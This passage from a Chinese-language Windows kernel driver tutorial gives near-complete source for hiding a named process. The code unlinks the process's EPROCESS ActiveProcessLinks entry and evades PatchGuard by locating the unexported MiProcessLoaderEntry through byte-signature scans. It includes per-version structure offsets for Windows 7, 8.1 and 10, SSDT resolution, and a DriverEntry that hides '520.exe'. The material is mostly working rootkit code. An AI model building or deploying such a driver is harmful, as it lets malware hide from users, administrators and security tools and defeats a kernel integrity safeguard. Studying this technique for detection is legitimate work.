        FILE_SHARE_READ, FILE_SYNCHRONOUS_IO_NONALERT);
    if (!NT_SUCCESS(status))
    {
        KdPrint(("ZwOpenFile Error! [error code: 0x%X]", status));
        return status;
    }
    // 创建一个节对象, 以 PE 结构中的 SectionALignment 大小对齐映射文件
    status = ZwCreateSection(&hSection, SECTION_MAP_READ | SECTION_MAP_WRITE, NULL, 0, PAGE_READWRITE, 0x1000000, hFile);
    if (!NT_SUCCESS(status))
    {
        ZwClose(hFile);
        KdPrint(("ZwCreateSection Error! [error code: 0x%X]", status));
        return status;
    }
    // 映射到内存
    status = ZwMapViewOfSection(hSection, NtCurrentProcess(), &pBaseAddress, 0, 1024, 0, &viewSize, ViewShare, MEM_TOP_DOWN, PAGE_READWRITE);
    if (!NT_SUCCESS(status))
    {
        ZwClose(hSection);
        ZwClose(hFile);
        KdPrint(("ZwMapViewOfSection Error! [error code: 0x%X]", status));
        return status;
    }

    // 返回数据
    *phFile = hFile;
    *phSection = hSection;
    *ppBaseAddress = pBaseAddress;

    return status;
}

// 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
ULONG GetIndexFromExportTable(PVOID pBaseAddress, PCHAR pszFunctionName)
{
    ULONG ulFunctionIndex = 0;
    // Dos Header
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)pBaseAddress;
    // NT Header
    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((PUCHAR)pDosHeader + pDosHeader->e_lfanew);
    // Export Table
    PIMAGE_EXPORT_DIRECTORY pExportTable = (PIMAGE_EXPORT_DIRECTORY)((PUCHAR)pDosHeader + pNtHeaders->OptionalHeader.DataDirectory[0].VirtualAddress);
    // 有名称的导出函数个数
    ULONG ulNumberOfNames = pExportTable->NumberOfNames;
    // 导出函数名称地址表
    PULONG lpNameArray = (PULONG)((PUCHAR)pDosHeader + pExportTable->AddressOfNames);
    PCHAR lpName = NULL;
    // 开始遍历导出表
    for (ULONG i = 0; i < ulNumberOfNames; i++)
    {
        lpName = (PCHAR)((PUCHAR)pDosHeader + lpNameArray[i]);
        // 判断是否查找的函数
        if (0 == _strnicmp(pszFunctionName, lpName, strlen(pszFunctionName)))
        {
            // 获取导出函数地址
            USHORT uHint = *(USHORT *)((PUCHAR)pDosHeader + pExportTable->AddressOfNameOrdinals + 2 * i);
            ULONG ulFuncAddr = *(PULONG)((PUCHAR)pDosHeader + pExportTable->AddressOfFunctions + 4 * uHint);
            PVOID lpFuncAddr = (PVOID)((PUCHAR)pDosHeader + ulFuncAddr);
            // 获取 SSDT 函数 Index
#ifdef _WIN64
            ulFunctionIndex = *(ULONG *)((PUCHAR)lpFuncAddr + 4);
#else
            ulFunctionIndex = *(ULONG *)((PUCHAR)lpFuncAddr + 1);
#endif
            break;
        }
    }

    return ulFunctionIndex;
}
```

## 进程隐藏过PatchGuard

### 基本原理

进程EPROCESS结构体存储着进程的一切信息，其中ActiveProcessLinks成员的数据类型是LIST_ENTRY，Flink指向下一个进程EPROCESS的ActiveProcessLinks成员地址，Blink指向上一个进程EPROCESS的ActiveProcessLinks成员地址。

可用`PsGetCurrentProcess`获取当前进程EPROCESS，用`PsGetProcessId`从EPROCESS进程结构中获取进程PID信息，用`PsGetProcessImageFileName`从EPROCESS中获取进程名称信息。

隐藏进程就是摘链，`ZwQuerySystemInformation`查询进程就是遍历链表。让上一个EPROCESS的ActiveProcessLinks的Flink指向下一个进程结构EPROCESS的ActivateProcessLinks成员地址，下一个进程结构EPROCESS成员ActivateProcessLinks的Blink指向上一个EPROCESS结构的ActivateProcessLinks成员地址。这样通过摘链实现指定进程的隐藏，且不影响进程的正常运行。

摘链对EPROCESS进程结构修改时触发PatchGuard机制，不能用普通的`RemoveEntryList`实现，要用未导出函数`MiProcessLoaderEntry`实现绕过。

ActivateProcessLinks在EPROCESS中偏移位置不同，这是各系统偏移值：

|  | Windows 7 | Windows 8.1 | Windows 10 |
| --- | --- | --- | --- |
| x86 | B8 | B8 | B8 |
| x64 | 188 | 2E8 | 2F0 |

编码实现：

```c++
// 隐藏指定进程(Bypass Patch Guard)
BOOLEAN HideProcess_Bypass_PatchGuard(PUCHAR pszHideProcessName) {
    PEPROCESS pFirstEProcess = NULL, pEProcess = NULL;
    ULONG ulOffset = 0;
    HANDLE hProcessId = NULL;
    PUCHAR pszProcessName = NULL;
    typedef_MiProcessLoaderEntry pMiProcessLoaderEntry = NULL;
    // 获取 MiProcessLoaderEntry 函数地址
    pMiProcessLoaderEntry = (typedef_MiProcessLoaderEntry)GetFuncAddr_MiProcessLoaderEntry();
    if (NULL == pMiProcessLoaderEntry)
        return FALSE;
    DbgPrint("pMiProcessLoaderEntry[0x%p]\n", pMiProcessLoaderEntry);
    // 根据不同系统, 获取相应偏移大小
    ulOffset = GetActiveProcessLinksOffset();
    if (0 == ulOffset) {
        DbgPrint("GetActiveProcessLinksOffset Error!\n");
        return FALSE;
    };
    // 获取当前进程结构对象
    pFirstEProcess = PsGetCurrentProcess();
    pEProcess = pFirstEProcess;
    // 开始遍历枚举进程
    do {
        // 从 EPROCESS 获取进程 PID
        hProcessId = PsGetProcessId(pEProcess);
        // 从 EPROCESS 获取进程名称
        pszProcessName = PsGetProcessImageFileName(pEProcess);
        // 隐藏指定进程
        if (0 == _stricmp(pszProcessName, pszHideProcessName)) {
            // 摘链(Bypass Patch Guard)
            pMiProcessLoaderEntry((PVOID)((PUCHAR)pEProcess + ulOffset), FALSE);
            // 显示
            DbgPrint("[Hide Process][%d][%s]\n", hProcessId, pszProcessName);
            break;
        };
        // 根据偏移计算下一个进程的 EPROCESS
        pEProcess = (PEPROCESS)((PUCHAR)(((PLIST_ENTRY)((PUCHAR)pEProcess + ulOffset))->Flink) - ulOffset);
    } while (pFirstEProcess != pEProcess);
    return TRUE;
};
```

### 源代码

Driver.h：

```c++
#ifndef _DRIVER_H_
#define _DRIVER_H_

#include <ntddk.h>

VOID DriverUnload(PDRIVER_OBJECT pDriverObject);
NTSTATUS DriverDefaultHandle(PDEVICE_OBJECT pDevObj, PIRP pIrp);

#endif
```

EnumProcess.h：

```c++
#ifndef _ENUM_PROCESS_H_
#define _ENUM_PROCESS_H_

#include <ntddk.h>

// 声明未导出函数
PUCHAR PsGetProcessImageFileName(PEPROCESS pEprocess);

// 遍历进程
BOOLEAN EnumProcess();

// 隐藏指定进程
BOOLEAN HideProcess(PUCHAR pszHideProcessName);

// 隐藏指定进程(Bypass Patch Guard)
BOOLEAN HideProcess_Bypass_PatchGuard(PUCHAR pszHideProcessName);

// 根据不同系统, 获取相应偏移大小
ULONG GetActiveProcessLinksOffset();

#endif
```

GetMiProcessLoaderEntry.h：

```c++
#ifndef _GET_MIPROCESSLOADERENTRY_H_
#define _GET_MIPROCESSLOADERENTRY_H_

#include <ntddk.h>

#ifndef _WIN64
    // 32
    typedef NTSTATUS(__stdcall *typedef_MiProcessLoaderEntry)(PVOID, BOOLEAN);
#else
    // 64
    typedef NTSTATUS(__fastcall *typedef_MiProcessLoaderEntry)(PVOID, BOOLEAN);
#endif

// 从 MmLoadSystemImage 中获取对应的 MiProcessLoaderEntry 特征码
// 其中, 32和64位的 Win7, Win8.1 直接从 MmLoadSystemImage 中搜索 MiProcessLoaderEntry
// 32和64位的 Win10 需要从 MmLoadSystemImage 中搜索 MiConstructLoaderEntry, 再从 MiConstructLoaderEntry 中搜索 MiProcessLoaderEntry
PVOID GetFuncAddr_MiProcessLoaderEntry();

// 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
PVOID GetFuncAddr_MmLoadSystemImage();

// 搜索特征码
PVOID SearchSpecialCode(PVOID pSearchBeginAddr, ULONG ulSearchLength, PUCHAR pSpecialCode, ULONG ulSpecialCodeLength);

#endif
```

SSDTFunction.h：

```c++
#ifndef _SSDT_FUNCTION_H_
#define _SSDT_FUNCTION_H_

#include <ntddk.h>
#include <ntimage.h>

#ifndef _WIN64
    // 32 Bits
    #pragma pack(1)
    typedef struct _SERVICE_DESCIPTOR_TABLE
    {
        PULONG ServiceTableBase;		  // SSDT基址
        PULONG ServiceCounterTableBase;   // SSDT中服务被调用次数计数器
        ULONG NumberOfService;            // SSDT服务个数
        PUCHAR ParamTableBase;		      // 系统服务参数表基址
    }SSDTEntry, *PSSDTEntry;
#pragma pack()
    // 直接获取 SSDT
    extern SSDTEntry __declspec(dllimport) KeServiceDescriptorTable;

#else
    // 64 Bits
    #pragma pack(1)
    typedef struct _SERVICE_DESCIPTOR_TABLE
    {
        PULONG ServiceTableBase;		  // SSDT基址
        PVOID ServiceCounterTableBase; // SSDT中服务被调用次数计数器
        ULONGLONG NumberOfService;     // SSDT服务个数
        PVOID ParamTableBase;		  // 系统服务参数表基址
    }SSDTEntry, *PSSDTEntry;
    #pragma pack()

#endif

// 获取 SSDT 函数地址
PVOID GetSSDTFunction(PCHAR pszFunctionName);

// 32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
PVOID GetSSDTAddress();

// 从 ntdll.dll 中获取 SSDT 函数索引号
ULONG GetSSDTFunctionIndex(UNICODE_STRING ustrDllFileName, PCHAR pszFunctionName);
// 内存映射文件
NTSTATUS DllFileMap(UNICODE_STRING ustrDllFileName, HANDLE *phFile, HANDLE *phSection, PVOID *ppBaseAddress);
// 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
ULONG GetIndexFromExportTable(PVOID pBaseAddress, PCHAR pszFunctionName);

#endif
```

Driver.c：

```c++
#include "Driver.h"
#include "EnumProcess.h"

NTSTATUS DriverEntry(PDRIVER_OBJECT pDriverObject, PUNICODE_STRING pRegPath)
{
    DbgPrint("Enter DriverEntry\n");

    NTSTATUS status = STATUS_SUCCESS;
    pDriverObject->DriverUnload = DriverUnload;
    for (ULONG i = 0; i < IRP_MJ_MAXIMUM_FUNCTION; i++)
    {
        pDriverObject->MajorFunction[i] = DriverDefaultHandle;
    }

    // 遍历进程
//    EnumProcess();

    // 隐藏指定进程(Bypass Patch Guard)
    HideProcess_Bypass_PatchGuard("520.exe");

    DbgPrint("Leave DriverEntry\n");
    return status;
}

VOID DriverUnload(PDRIVER_OBJECT pDriverObject)
{
}

NTSTATUS DriverDefaultHandle(PDEVICE_OBJECT pDevObj, PIRP pIrp)
{
    NTSTATUS status = STATUS_SUCCESS;
    pIrp->IoStatus.Status = status;
    pIrp->IoStatus.Information = 0;
    IoCompleteRequest(pIrp, IO_NO_INCREMENT);

    return status;
}
```

EnumProcess.c：

```c++
#include "EnumProcess.h"
#include "GetMiProcessLoaderEntry.h"

// 遍历进程
BOOLEAN EnumProcess()
{
    PEPROCESS pFirstEProcess = NULL, pEProcess = NULL;
    ULONG ulOffset = 0;
    HANDLE hProcessId = NULL;
    PUCHAR pszProcessName = NULL;

    // 根据不同系统, 获取相应偏移大小
    ulOffset = GetActiveProcessLinksOffset();
    if (0 == ulOffset)
    {
        DbgPrint("GetActiveProcessLinksOffset Error!\n");
        return FALSE;
    }

    // 获取当前进程结构对象
    pFirstEProcess = PsGetCurrentProcess();
    pEProcess = pFirstEProcess;

    // 开始遍历枚举进程
    do
    {
        // 从 EPROCESS 获取进程 PID
        hProcessId = PsGetProcessId(pEProcess);
        // 从 EPROCESS 获取进程名称
        pszProcessName = PsGetProcessImageFileName(pEProcess);
        // 显示
        DbgPrint("[%d]%s\n", hProcessId, pszProcessName);

        // 根据偏移计算下一个进程的 EPROCESS
        pEProcess = (PEPROCESS)((PUCHAR)(((PLIST_ENTRY)((PUCHAR)pEProcess + ulOffset))->Flink) - ulOffset);

    } while (pFirstEProcess != pEProcess);

    return TRUE;
}

// 隐藏指定进程(Bypass Patch Guard)
BOOLEAN HideProcess_Bypass_PatchGuard(PUCHAR pszHideProcessName)
{
    PEPROCESS pFirstEProcess = NULL, pEProcess = NULL;
    ULONG ulOffset = 0;
    HANDLE hProcessId = NULL;
    PUCHAR pszProcessName = NULL;
    typedef_MiProcessLoaderEntry pMiProcessLoaderEntry = NULL;

    // 获取 MiProcessLoaderEntry 函数地址
    pMiProcessLoaderEntry = (typedef_MiProcessLoaderEntry)GetFuncAddr_MiProcessLoaderEntry();
    if (NULL == pMiProcessLoaderEntry)
    {
        return FALSE;
    }
    DbgPrint("pMiProcessLoaderEntry[0x%p]\n", pMiProcessLoaderEntry);

    // 根据不同系统, 获取相应偏移大小
    ulOffset = GetActiveProcessLinksOffset();
    if (0 == ulOffset)
    {
        DbgPrint("GetActiveProcessLinksOffset Error!\n");
        return FALSE;
    }

    // 获取当前进程结构对象
    pFirstEProcess = PsGetCurrentProcess();
    pEProcess = pFirstEProcess;

    // 开始遍历枚举进程
    do
    {
        // 从 EPROCESS 获取进程 PID
        hProcessId = PsGetProcessId(pEProcess);
        // 从 EPROCESS 获取进程名称
        pszProcessName = PsGetProcessImageFileName(pEProcess);

        // 隐藏指定进程
        if (0 == _stricmp(pszProcessName, pszHideProcessName))
        {
            // 摘链(Bypass Patch Guard)
            pMiProcessLoaderEntry((PVOID)((PUCHAR)pEProcess + ulOffset), FALSE);
            // 显示
            DbgPrint("[Hide Process][%d][%s]\n", hProcessId, pszProcessName);
            break;
        }

        // 根据偏移计算下一个进程的 EPROCESS
        pEProcess = (PEPROCESS)((PUCHAR)(((PLIST_ENTRY)((PUCHAR)pEProcess + ulOffset))->Flink) - ulOffset);

    } while (pFirstEProcess != pEProcess);

    return TRUE;
}

// 根据不同系统, 获取相应偏移大小
ULONG GetActiveProcessLinksOffset()
{
    ULONG ulOffset = 0;
    RTL_OSVERSIONINFOW osInfo = {0};
    NTSTATUS status = STATUS_SUCCESS;
    // 获取系统版本信息
    status = RtlGetVersion(&osInfo);
    if (!NT_SUCCESS(status))
    {
        DbgPrint("RtlGetVersion Error[0x%X]\n", status);
        return ulOffset;
    }
    // 判断系统版本
    switch (osInfo.dwMajorVersion)
    {
    case 6:
    {
        switch (osInfo.dwMinorVersion)
        {
        case 1:
        {
            // Win7
#ifdef _WIN64
            // 64 Bits
            ulOffset = 0x188;
#else
            // 32 Bits
            ulOffset = 0x0B8;
#endif
            break;
        }
        case 2:
        {
            // Win8
#ifdef _WIN64
            // 64 Bits
#else
            // 32 Bits
#endif
            break;
        }
        case 3:
        {
            // Win8.1
#ifdef _WIN64
            // 64 Bits
            ulOffset = 0x2E8;
#else
            // 32 Bits
            ulOffset = 0x0B8;
#endif
            break;
        }
        default:
            break;
        }
        break;
    }
    case 10:
    {
        // Win10
#ifdef _WIN64
        // 64 Bits
        ulOffset = 0x2F0;
#else
        // 32 Bits
        ulOffset = 0x0B8;
#endif
        break;
    }
    default:
        break;
    }

    return ulOffset;
}
```

GetMiProcessLoaderEntry.c：

```c++
#include "GetMiProcessLoaderEntry.h"
#include "SSDTFunction.h"

// 从 MmLoadSystemImage 中获取对应的 MiProcessLoaderEntry 特征码
// 其中, 32和64位的 Win7, Win8.1 直接从 MmLoadSystemImage 中搜索 MiProcessLoaderEntry
// 32和64位的 Win10 需要从 MmLoadSystemImage 中搜索 MiConstructLoaderEntry, 再从 MiConstructLoaderEntry 中搜索 MiProcessLoaderEntry
PVOID GetFuncAddr_MiProcessLoaderEntry()
{
    NTSTATUS status = STATUS_SUCCESS;
    RTL_OSVERSIONINFOW osVersionInfo = { 0 };
    PVOID pMmLoadSystemImage = NULL;
    PVOID pMiConstructLoaderEntry = NULL;
    PVOID pMiProcessLoaderEntry = NULL;
    UCHAR pSpecialCode[256] = { 0 };
    ULONG ulSpecialCodeLength = 256;
    ULONG ulSearchLength = 0x1000;
    PVOID pSearchResultAddr = NULL;
    LONG lOffset = 0;
    RtlZeroMemory(pSpecialCode, ulSpecialCodeLength);

    // 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
    pMmLoadSystemImage = GetFuncAddr_MmLoadSystemImage();
    if (NULL == pMmLoadSystemImage)
    {
        return pMiProcessLoaderEntry;
    }
    DbgPrint("pMmLoadSystemImage[0x%p]\n", pMmLoadSystemImage);

    // 获取系统版本信息
    RtlGetVersion(&osVersionInfo);
    if (6 == osVersionInfo.dwMajorVersion)
    {
        // Win7
        if (1 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x6a;
            pSpecialCode[1] = 0x01;
            pSpecialCode[2] = 0x56;
            pSpecialCode[3] = 0xe8;
            ulSpecialCodeLength = 4;
#else
            // 64 Bits
            pSpecialCode[0] = 0xba;
            pSpecialCode[1] = 0x01;
            pSpecialCode[2] = 0x00;
            pSpecialCode[3] = 0x00;
            pSpecialCode[4] = 0x00;
            pSpecialCode[5] = 0x48;
            pSpecialCode[6] = 0x8b;
            pSpecialCode[7] = 0xcd;
            pSpecialCode[8] = 0xe8;
            ulSpecialCodeLength = 9;
#endif
        }
        // Win8
        else if (2 == osVersionInfo.dwMinorVersion)
        {

        }
        // Win8.1
        else if (3 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x89;
            pSpecialCode[1] = 0x74;
            pSpecialCode[2] = 0x24;
            pSpecialCode[3] = 0x1c;
            pSpecialCode[4] = 0x8b;
            pSpecialCode[5] = 0xcf;
            pSpecialCode[6] = 0xe8;
            ulSpecialCodeLength = 7;
#else
            // 64 Bits
            pSpecialCode[0] = 0x41;
            pSpecialCode[1] = 0x83;
            pSpecialCode[2] = 0xcc;
            pSpecialCode[3] = 0x04;
            pSpecialCode[4] = 0xe8;
            ulSpecialCodeLength = 5;
#endif
        }
    }
    // Win10
    else if (10 == osVersionInfo.dwMajorVersion)
    {
        // 先获取 MiConstructLoaderEntry, 再获取 MiProcessLoaderEntry
#ifndef _WIN64
        // 32 Bits
        pSpecialCode[0] = 0x8d;
        pSpecialCode[1] = 0x54;
        pSpecialCode[2] = 0x24;
        pSpecialCode[3] = 0x4c;
        pSpecialCode[4] = 0x50;
        pSpecialCode[5] = 0xe8;
        ulSpecialCodeLength = 6;
        // 搜索特征码
        pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
        if (NULL == pSearchResultAddr)
        {
            return pMiProcessLoaderEntry;
        }
        // 获取偏移值
        lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
        // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
        pMiConstructLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);
        // 继续搜索
        pSpecialCode[0] = 0x8b;
        pSpecialCode[1] = 0xcb;
        pSpecialCode[2] = 0x42;
        pSpecialCode[3] = 0xe8;
        ulSpecialCodeLength = 4;
        pMmLoadSystemImage = pMiConstructLoaderEntry;
#else
        // 64 Bits
        pSpecialCode[0] = 0x48;
        pSpecialCode[1] = 0x8b;
        pSpecialCode[2] = 0xcf;
        pSpecialCode[3] = 0x89;
        pSpecialCode[4] = 0x44;
        pSpecialCode[5] = 0x24;
        pSpecialCode[6] = 0x20;
        pSpecialCode[7] = 0xe8;
        ulSpecialCodeLength = 8;
        // 搜索特征码
        pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
        if (NULL == pSearchResultAddr)
        {
            return pMiProcessLoaderEntry;
        }
        // 获取偏移值
        lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
        // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
        pMiConstructLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);
        // 继续搜索
        pSpecialCode[0] = 0xba;
        pSpecialCode[1] = 0x01;
        pSpecialCode[2] = 0x00;
        pSpecialCode[3] = 0x00;
        pSpecialCode[4] = 0x00;
        pSpecialCode[5] = 0x48;
        pSpecialCode[6] = 0x8b;
        pSpecialCode[7] = 0xcf;
        pSpecialCode[8] = 0xe8;
        ulSpecialCodeLength = 9;
        pMmLoadSystemImage = pMiConstructLoaderEntry;
#endif
    }
    // 其它版本
    else
    {

    }

    // 搜索特征码
    pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
    if (NULL == pSearchResultAddr)
    {
        return pMiProcessLoaderEntry;
    }
    // 获取偏移值
    lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
    // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
    pMiProcessLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);

    return pMiProcessLoaderEntry;
}

// 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
PVOID GetFuncAddr_MmLoadSystemImage()
{
    NTSTATUS status = STATUS_SUCCESS;
    RTL_OSVERSIONINFOW osVersionInfo = { 0 };
    PVOID pNtSetSystemInformation = NULL;
    PVOID pMmLoadSystemImage = NULL;
    UCHAR pSpecialCode[256] = { 0 };
    ULONG ulSpecialCodeLength = 256;
    ULONG ulSearchLength = 0x1000;
    PVOID pSearchResultAddr = NULL;
    LONG lOffset = 0;
    RtlZeroMemory(pSpecialCode, ulSpecialCodeLength);

    // 从 SSDT 中获取 NtSetSystemInformation 函数地址
    pNtSetSystemInformation = GetSSDTFunction("NtSetSystemInformation");
    if (NULL == pNtSetSystemInformation)
    {
        return pMmLoadSystemImage;
    }

    // 获取系统版本信息
    RtlGetVersion(&osVersionInfo);
    if (6 == osVersionInfo.dwMajorVersion)
    {
        // Win7
        if (1 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0xd8;
            pSpecialCode[1] = 0x50;
            pSpecialCode[2] = 0xe8;
            ulSpecialCodeLength = 3;
#else
            // 64 Bits
            pSpecialCode[0] = 0x48;
            pSpecialCode[1] = 0x8d;
            pSpecialCode[2] = 0x4c;
            pSpecialCode[3] = 0x24;
            pSpecialCode[4] = 0x38;
            pSpecialCode[5] = 0xe8;
            ulSpecialCodeLength = 6;
#endif
        }
        // Win8
        else if (2 == osVersionInfo.dwMinorVersion)
        {

        }
        // Win8.1
        else if (3 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x8d;
            pSpecialCode[1] = 0x85;
            pSpecialCode[2] = 0x10;
            pSpecialCode[3] = 0xff;
            pSpecialCode[4] = 0xff;
            pSpecialCode[5] = 0xff;
            pSpecialCode[6] = 0x50;
            pSpecialCode[7] = 0xe8;
            ulSpecialCodeLength = 8;
#else
            // 64 Bits
            pSpecialCode[0] = 0x48;
            pSpecialCode[1] = 0x8d;
            pSpecialCode[2] = 0x8c;
            pSpecialCode[3] = 0x24;
            pSpecialCode[4] = 0x00;
            pSpecialCode[5] = 0x02;
            pSpecialCode[6] = 0x00;
            pSpecialCode[7] = 0x00;
            pSpecialCode[8] = 0xe8;
            ulSpecialCodeLength = 9;
#endif
        }
    }
    // Win10
    else if (10 == osVersionInfo.dwMajorVersion)
    {
#ifndef _WIN64
        // 32 Bits
        pSpecialCode[0] = 0x8d;
        pSpecialCode[1] = 0x85;
        pSpecialCode[2] = 0x04;
        pSpecialCode[3] = 0xff;
        pSpecialCode[4] = 0xff;
        pSpecialCode[5] = 0xff;
        pSpecialCode[6] = 0x50;
        pSpecialCode[7] = 0xe8;
        ulSpecialCodeLength = 8;
#else
        // 64 Bits
        pSpecialCode[0] = 0x48;
        pSpecialCode[1] = 0x8d;
        pSpecialCode[2] = 0x8c;
        pSpecialCode[3] = 0x24;
        pSpecialCode[4] = 0x48;
        pSpecialCode[5] = 0x02;
        pSpecialCode[6] = 0x00;
        pSpecialCode[7] = 0x00;
        pSpecialCode[8] = 0xe8;
        ulSpecialCodeLength = 9;
#endif
    }
    // 其它版本
    else
    {

    }

    // 搜索特征码
    pSearchResultAddr = SearchSpecialCode(pNtSetSystemInformation, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
    if (NULL == pSearchResultAddr)
    {
        return pMmLoadSystemImage;
    }
    // 获取偏移值
    lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
    // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
    pMmLoadSystemImage = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);

    return pMmLoadSystemImage;
}

// 搜索特征码
PVOID SearchSpecialCode(PVOID pSearchBeginAddr, ULONG ulSearchLength, PUCHAR pSpecialCode, ULONG ulSpecialCodeLength)
{
    PVOID pDestAddr = NULL;
    PUCHAR pBeginAddr = (PUCHAR)pSearchBeginAddr;
    PUCHAR pEndAddr = pBeginAddr + ulSearchLength;
    PUCHAR i = NULL;
    ULONG j = 0;

    for (i = pBeginAddr; i <= pEndAddr; i++)
    {
        // 遍历特征码
        for (j = 0; j < ulSpecialCodeLength; j++)
        {
            // 判断地址是否有效
            if (FALSE == MmIsAddressValid((PVOID)(i + j)))
            {
                break;;
            }
            // 匹配特征码
            if (*(PUCHAR)(i + j) != pSpecialCode[j])
            {
                break;
            }
        }
        // 匹配成功
        if (j >= ulSpecialCodeLength)
        {
            pDestAddr = (PVOID)i;
            break;
        }
    }

    return pDestAddr;
}
```

SSDTFunction.c：

```c++
#include "SSDTFunction.h"

// 获取 SSDT 函数地址
PVOID GetSSDTFunction(PCHAR pszFunctionName)
{
    UNICODE_STRING ustrDllFileName;
    ULONG ulSSDTFunctionIndex = 0;
    PVOID pFunctionAddress = NULL;
    PSSDTEntry pServiceDescriptorTable = NULL;
    ULONG ulOffset = 0;

    RtlInitUnicodeString(&ustrDllFileName, L"\\??\\C:\\Windows\\System32\\ntdll.dll");
    // 从 ntdll.dll 中获取 SSDT 函数索引号
    ulSSDTFunctionIndex = GetSSDTFunctionIndex(ustrDllFileName, pszFunctionName);

    //32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
    pServiceDescriptorTable = GetSSDTAddress();

    // 根据索引号, 从SSDT表中获取对应函数偏移地址并计算出函数地址
#ifndef _WIN64
    // 32 Bits
    pFunctionAddress = (PVOID)pServiceDescriptorTable->ServiceTableBase[ulSSDTFunctionIndex];
#else
    // 64 Bits
    ulOffset = pServiceDescriptorTable->ServiceTableBase[ulSSDTFunctionIndex] >> 4;
    pFunctionAddress = (PVOID)((PUCHAR)pServiceDescriptorTable->ServiceTableBase + ulOffset);
#endif

    // 显示
    DbgPrint("[%s][SSDT Addr:0x%p][Index:%d][Address:0x%p]\n", pszFunctionName, pServiceDescriptorTable, ulSSDTFunctionIndex, pFunctionAddress);

    return pFunctionAddress;
}

// 32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
PVOID GetSSDTAddress()
{
    PVOID pServiceDescriptorTable = NULL;
    PVOID pKiSystemCall64 = NULL;
    UCHAR ulCode1 = 0;
    UCHAR ulCode2 = 0;
    UCHAR ulCode3 = 0;
    // 注意使用有符号整型
    LONG lOffset = 0;

#ifndef _WIN64
    // 32 Bits
    pServiceDescriptorTable = (PVOID)(&KeServiceDescriptorTable);
#else
    // 64 Bits
    // 获取 KiSystemCall64 函数地址
    pKiSystemCall64 = (PVOID)__readmsr(0xC0000082);
    // 搜索特征码 4C8D15
    for (ULONG i = 0; i < 1024; i++)
    {
        // 获取内存数据
        ulCode1 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i));
        ulCode2 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i + 1));
        ulCode3 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i + 2));
        // 判断
        if (0x4C == ulCode1 &&
            0x8D == ulCode2 &&
            0x15 == ulCode3)
        {
            // 获取偏移
            lOffset = *((PLONG)((PUCHAR)pKiSystemCall64 + i + 3));
            // 根据偏移计算地址
            pServiceDescriptorTable = (PVOID)(((PUCHAR)pKiSystemCall64 + i) + 7 + lOffset);
            break;
        }
    }
#endif

    return pServiceDescriptorTable;
}

// 从 ntdll.dll 中获取 SSDT 函数索引号
ULONG GetSSDTFunctionIndex(UNICODE_STRING ustrDllFileName, PCHAR pszFunctionName)
{
    ULONG ulFunctionIndex = 0;
    NTSTATUS status = STATUS_SUCCESS;
    HANDLE hFile = NULL;
    HANDLE hSection = NULL;
    PVOID pBaseAddress = NULL;

    // 内存映射文件
    status = DllFileMap(ustrDllFileName, &hFile, &hSection, &pBaseAddress);
    if (!NT_SUCCESS(status))
    {
        KdPrint(("DllFileMap Error!\n"));
        return ulFunctionIndex;
    }

    // 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
    ulFunctionIndex = GetIndexFromExportTable(pBaseAddress, pszFunctionName);

    // 释放
    ZwUnmapViewOfSection(NtCurrentProcess(), pBaseAddress);
    ZwClose(hSection);
    ZwClose(hFile);

    return ulFunctionIndex;
}

// 内存映射文件
NTSTATUS DllFileMap(UNICODE_STRING ustrDllFileName, HANDLE *phFile, HANDLE *phSection, PVOID *ppBaseAddress)
{
    NTSTATUS status = STATUS_SUCCESS;
    HANDLE hFile = NULL;
    HANDLE hSection = NULL;
    OBJECT_ATTRIBUTES objectAttributes = { 0 };
    IO_STATUS_BLOCK iosb = { 0 };
    PVOID pBaseAddress = NULL;
    SIZE_T viewSize = 0;
    // 打开 DLL 文件, 并获取文件句柄
    InitializeObjectAttributes(&objectAttributes, &ustrDllFileName, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    status = ZwOpenFile(&hFile, GENERIC_READ, &objectAttributes, &iosb,
        FILE_SHARE_READ, FILE_SYNCHRONOUS_IO_NONALERT);
    if (!NT_SUCCESS(status))
    {
